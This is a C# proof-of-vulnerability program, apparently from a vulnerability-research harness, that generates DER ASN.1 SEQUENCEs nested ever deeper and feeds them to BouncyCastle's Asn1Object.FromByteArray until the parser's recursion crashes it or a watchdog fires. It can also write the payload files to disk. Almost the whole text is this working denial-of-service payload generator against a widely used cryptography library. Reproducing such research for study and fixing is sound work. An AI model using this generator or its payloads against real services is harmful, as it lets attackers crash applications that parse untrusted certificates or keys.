// PoV — BouncyCastle.Cryptography, nested ASN.1 SEQUENCE. Uses the shared NuGet harness
// (ttt/nuget/Ttt.PovRunner): generate g(n), consume, one line per level until the consumer dies or the
// watchdog fires.
//
//   dotnet run                      escalate g(1), g(2), ...
//   dotnet run -- --emit ../input   rewrite the committed payloads
//
// Built from the .NET TTT finding for this loader (results/ttt-analysis.txt): the self-referential
// Asn1Sequence -> Asn1Encodable -> elements composite and its triggered decode traversal. A DER
// SEQUENCE (tag 0x30) nested n deep wrapping a NULL; Asn1Object.FromByteArray parses the TLV tree and
// recurses once per level. (Same nested-DER-SEQUENCE payload family as the mvn/pypi ASN.1 instances.)
using Ttt.PovRunner;
using Org.BouncyCastle.Asn1;

// DER length octets for a content length n (short form < 0x80, else long form).
static byte[] DerLen(int n)
{
    if (n < 0x80) return new[] { (byte)n };
    var body = new List<byte>();
    for (var v = n; v > 0; v >>= 8) body.Insert(0, (byte)(v & 0xff));
    var outp = new List<byte> { (byte)(0x80 | body.Count) };
    outp.AddRange(body);
    return outp.ToArray();
}

// `level` nested SEQUENCE (0x30) TLVs around a NULL (0x05 0x00). Headers are computed innermost-out
// and joined once, so generation is O(n) rather than O(n^2).
static byte[] Generate(int level)
{
    var n = Math.Max(1, level);
    var inner = new byte[] { 0x05, 0x00 };          // NULL
    var headers = new List<byte[]>();
    var length = inner.Length;
    for (var i = 0; i < n; i++)
    {
        var h = new List<byte> { 0x30 };
        h.AddRange(DerLen(length));
        var hb = h.ToArray();
        headers.Add(hb);
        length += hb.Length;
    }
    headers.Reverse();
    using var ms = new MemoryStream();
    foreach (var h in headers) ms.Write(h, 0, h.Length);
    ms.Write(inner, 0, inner.Length);
    return ms.ToArray();
}

static void Consume(byte[] data)
{
    // Parses the DER TLV tree into the Asn1Object model, descending once per nested SEQUENCE.
    Asn1Object.FromByteArray(data);
}

return BoundedRunner.Run(args, Generate, Consume, "nested-sequence-{0}.der");
